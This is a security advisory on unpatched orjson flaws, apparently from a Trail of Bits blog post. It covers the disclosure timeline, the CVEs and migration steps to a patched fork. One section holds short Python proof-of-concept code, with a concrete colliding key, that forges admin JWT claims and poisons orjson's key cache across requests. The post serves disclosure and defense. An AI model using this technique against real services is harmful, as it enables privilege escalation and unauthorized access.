---
title: Unpatched critical vulnerabilities in orjson
source: https://blog.trailofbits.com/2026/12/10/unpatched-critical-vulnerabilities-in-orjson/
source_host: blog.trailofbits.com
clip_date: 2026-12-10T21:10:13+08:00
trace_id: e2cbb472-487d-4956-8e17-9d9b891f798a
content_hash: 935de67d05defa0d1d89364e9e7b1b7f7b7ead339001cc293b9bd6521379397b
status: synced
tags: []
series: null
feed_source: Trail of Bits
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43275244-d011-81fd-8a97-f2965e1764a4
ioc:
  cves:
    - CVE-2026-111182
    - CVE-2026-111186
    - CVE-2026-111189
    - CVE-2026-120505
    - CVE-2026-120506
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

Unpatched vulnerabilities in `orjson`, a Python library for working with JSON, can allow arbitrary code execution when serializing untrusted data and allow attackers to alter what an application reads when parsing untrusted JSON. Trail of Bits and OpenAI independently found vulnerabilities in the library, and both teams demonstrated code execution in their tests. We consider these vulnerabilities to be a severe risk, as about 3,000 packages depend on `orjson` directly and 17,000 depend on it indirectly; the library is downloaded around eight million times per day.

There is no patched upstream release of `orjson`. Despite repeated outreach attempts, the maintainer did not acknowledge or fix these vulnerabilities. [Starting on August 6, 2026](#appendix-disclosure-timeline), Trail of Bits reached out to the maintainer twice, and OpenAI and CERT also tried to make contact. Seth Larson from the Python Software Foundation received only a single reply from the maintainer, and followed up several times. Meanwhile, the maintainer shipped two new `orjson` releases without fixing the reported issues.

If you use `orjson`, migrate to the Python standard library’s [`json`](https://docs.python.org/3/library/json.html#module-json) module or to [`pydantic_core`](https://pydantic.dev/docs/validation/dev/concepts/json/#partial-json-parsing) if they meet your performance and API needs. If you can’t switch right away, use [`meteorjson`](https://github.com/trailofbits/meteorjson), our temporary fork, while you plan a longer-term migration.

Affected versions include the latest `orjson` 3.13.0 version, the entire 3.12.x and 3.11.x series, and releases going back at least to `orjson` 3.10.6 (released in July 2024). Older versions may also be affected, so do not downgrade as a workaround.

## What we demonstrated

The vulnerabilities we found are exploitable under real-world conditions. The video below shows one of these exploits in a demo app:

Video: An orjson exploit in a demo app

Meanwhile, a cache-poisoning deserialization vulnerability offers a pathway to privilege escalation. OpenAI researchers discovered that a weak hash function in an `orjson` key-value caching optimization can be misused to forge or rewrite JSON payloads, both within a single deserialization operation and in a persistent fashion between multiple separate deserializations.

Consider this example of `orjson` being used to process JWT payloads. The attacker is able to exploit the deserialization vulnerability to effectively forge a valid admin JWT token:

```python
import json, jwt, secrets  # jwt from PyJWT
import orjson

jwt_key = secrets.token_bytes(32)

# say the attacker can control a key name in the JWT payload,
# either partially (e.g. a suffix) or fully
attacker_chosen = "tkim2bobgfja6gmln7n"
claims = {"admin": False, f"group:{attacker_chosen}": True}

# the attacker obtains a valid JWT for that payload
token = jwt.encode(claims, jwt_key, algorithm="HS256")

# the JWT is valid; deserializing with `json` produces the expected result.
# but orjson's deserialization erroneously gives the user admin permissions!
payload = jwt.api_jws.decode(token, jwt_key, algorithms=["HS256"])
print(json.loads(payload))   # {'admin': False, 'group:tkim2bobgfja6gmln7n': True}
print(orjson.loads(payload)) # {'admin': True}
```

The `orjson` deserialization cache persists data across deserialization operations. Attackers can abuse the vulnerability we identified to induce collisions, evictions, and overwrites of cached key-values at will. This results in an extraordinary ability to manipulate the data deserialized from both attackers’ own requests, as well as requests from innocent users:

```python
import orjson

# an earlier request puts "admin" in the worker's key cache
orjson.loads(b'{"admin":false}')

# a later request sends an unrelated key
# which is deserialized as "admin"!
print(orjson.loads(b'{"group:tkim2bobgfja6gmln7n":true}'))  # {'admin': True}
```

Our teams discovered these vulnerabilities using GPT-5.6, GPT-6, and GPT-6 Cyber.

## What meteorjson changes

While we recommend migrating to the Python standard library’s [json](https://docs.python.org/3/library/json.html#module-json) module or to [`pydantic_core`](https://pydantic.dev/docs/validation/dev/concepts/json/#partial-json-parsing), these options also come with performance and API considerations: `orjson` is approximately ten times faster than the standard JSON library in Python, and has [built-in support for NumPy types](https://github.com/ijl/orjson#numpy) (which is not built into other libraries).

Because our attempts to collaborate with the maintainer were unsuccessful, and because some workloads depend on `orjson` ’s capabilities, we chose to create [meteorjson](https://github.com/trailofbits/meteorjson), a temporary fork. We will continue to patch other bugs as they’re discovered.

`meteorjson` preserves the same API as `orjson` 3.13, and we tested it against major downstream dependencies. Its changes are limited to fixes for the vulnerabilities we found in the original `orjson` project (as well as some CI improvements). We also added a [threat model](https://github.com/trailofbits/meteorjson/security/policy) based on the explicit trust boundaries assumed by the project.

From now until May 31, 2027, Trail of Bits will fix confirmed security vulnerabilities in `meteorjson`, regardless of whether we discover them or receive reports from other researchers. We will consider porting new changes from upstream during our maintenance period if their usefulness justifies the time investment. Contact us if you’d like to discuss contributions or longer-term maintenance.

## Migrating to meteorjson

You can install our `migrate-orjson-to-meteorjson` skill from [our skills repository](https://github.com/trailofbits/skills) to ask your agent to perform the migration automatically for you.

If you’d prefer to do it manually, first update your imports:

```bash
# Linux (GNU sed)
find . -type f -name '*.py' -exec sed -E -i \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +

# macOS
find . -type f -name '*.py' -exec sed -E -i '' \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +
```

The command searches for every Python file in the project, and then replaces the import using two rules:

1.  `import orjson` → `import meteorjson as orjson`
2.  `from orjson import` → `from meteorjson import`

Update other import forms manually, including aliased imports and imports containing multiple modules on a single line. Also, review the changes because these commands can also modify matching text inside multiline strings.

Update your project’s dependencies too. If you use `uv`, run the following commands:

```bash
uv add meteorjson
uv remove orjson
```

Or for `requirements.txt:`

```bash
# Linux (GNU sed)
sed -E -i \
  's/^[[:space:]]*orjson([[:space:]]|\[|[<>=!~;@#]|$).*/meteorjson>=3.12,<4/' \
  requirements.txt

# macOS
sed -E -i '' \
  's/^[[:space:]]*orjson([[:space:]]|\[|[<>=!~;@#]|$).*/meteorjson>=3.12,<4/' \
  requirements.txt
```

While the command above should work in general, we recommend reviewing the changes and running your project’s entire test suite before publishing.

## Checking for transitive dependencies that use orjson

After installing your project, run the following commands to check whether any of its transitive dependencies still require `orjson`:

```bash
# With uv
uv tree --frozen --invert --package orjson

# With pip (assume inside virtual environment)
python3 -m pip show orjson | grep "Required-by: "
```

In the uv output, look for packages that depend on `orjson`. In the pip output, check whether the Required-by field lists any packages. If it does, look for an updated release of those packages that no longer requires `orjson`.

If no suitable update is available, you can try a temporary compatibility shim. It installs an import hook that redirects `orjson` imports to `meteorjson`, including imports from third-party packages. The shim can fail if, for example, `orjson` loads before the hook runs, another import hook interferes, or a dependency relies on an API incompatible with `orjson` 3.13.0, among other reasons.

```bash
# With uv
uv add 'meteorjson[orjson]'

# With pip
python3 -m pip install 'meteorjson[orjson]'
```

However, redirecting imports does not remove the original `orjson` package. If you use uv and want to exclude it from dependency resolution, add the following setting under `[tool.uv]` in `pyproject.toml`:

```toml
[tool.uv]
exclude-dependencies = ["orjson"]
```

Then, sync and verify that the original package is no longer installed.

## What happens after the maintenance window closes?

Trail of Bits will maintain `meteorjson` through May 31, 2027. We will explore transferring maintenance to another organization or finding a more sustainable way to support the fork. Neither ongoing support nor a handoff is guaranteed, so plan to migrate off `meteorjson` before the maintenance window closes. If you would like to discuss taking over the maintenance of `meteorjson`, or if you want help working through security reports for your own project, you can [contact Trail of Bits](https://trailofbits.com/contact/).

## Acknowledgements

We would like to thank everyone who helped with the disclosure or offered feedback on this post—in particular, Seth Larson, Jacob Finkelman, Vijay Sarvepalli, Facundo Tuesca, William Woodruff, Zanie Blue, Konstantin Schütze, Ee Durbin, Pieter Hooimeijer, Jelle Zijlstra, Kevin Liu, Charlie Marsh, Jamie Brim, Mikhail Sosonkin, and Drew Hintz. We would also like to acknowledge the hard work and dedication of open-source maintainers.

## Appendix: Disclosure timeline

The disclosure timeline was as follows:

-   July 25, 2026: Trail of Bits discovers the issue in `orjson`.
-   August 6, 2026: Trail of Bits sends the first disclosure email to the `orjson` maintainer.
-   August 14, 2026: Release of `orjson` [3.12.0](https://github.com/ijl/orjson/releases/tag/3.12.0) with a refactor of the code, but without fixing the issue.
-   August 19, 2026: OpenAI independently discovers issues in `orjson` and contacts security engineers [Jacob Finkelman](https://rustfoundation.org/media/an-ai-security-engineer-in-residence-for-the-rust-ecosystem/) (Rust Foundation) and [Seth Larson](https://sethmlarson.dev/) (Python Software Foundation) for coordination help.
-   August 19, 2026: [Seth Larson](https://sethmlarson.dev/) sends an initial message to the maintainer about discovered vulnerabilities and requests a threat model.
-   August 24, 2026: Seth Larson sends a follow-up.
-   August 26, 2026: Seth Larson receives a reply from the maintainer. However, the maintainer neither confirms the vulnerabilities nor shares a threat model. Seth follows up the same day, requesting a threat model and asking whether the vulnerability reports would be accepted.
-   September 4, 2026: Seth Larson follows up again.
-   September 8, 2026: Seth Larson follows up and sets a November 17, 2026 deadline for the advisory.
-   September 24, 2026: Trail of Bits follows up.
-   September 29, 2026: Seth Larson follows up again.
-   October 7, 2026: Release of `orjson` [3.13.0](https://github.com/ijl/orjson/releases/tag/3.13.0), without acknowledgment or fixes of the identified issues.
-   October 14, 2026: Seth Larson follows up after the 3.13.0 release.
-   October 15, 2026: OpenAI CNA assigns [CVE-2026-111182](https://www.cve.org/CVERecord?id=CVE-2026-111182), [CVE-2026-111186](https://www.cve.org/CVERecord?id=CVE-2026-111186), and [CVE-2026-111189](https://www.cve.org/CVERecord?id=CVE-2026-111189).
-   October 26, 2026: Beginning of the disclosure process with [CERT.org](http://cert.org/).
-   November 2, 2026: [CERT.org](http://cert.org/) acknowledges the issues and assigns two CVE identifiers: [CVE-2026-120505](https://www.cve.org/CVERecord?id=CVE-2026-120505) and [CVE-2026-120506](https://www.cve.org/CVERecord?id=CVE-2026-120506). They also state that they were unable to reach the maintainer.
-   November 17, 2026: Deadline expires without a further reply from the maintainer, 103 days from Trail of Bits’ disclosure and 90 days from OpenAI’s.
-   November 23, 2026: OpenAI and Trail of Bits connect the independent discoveries and begin collaborating.
-   December 10, 2026: Release of the public disclosure.
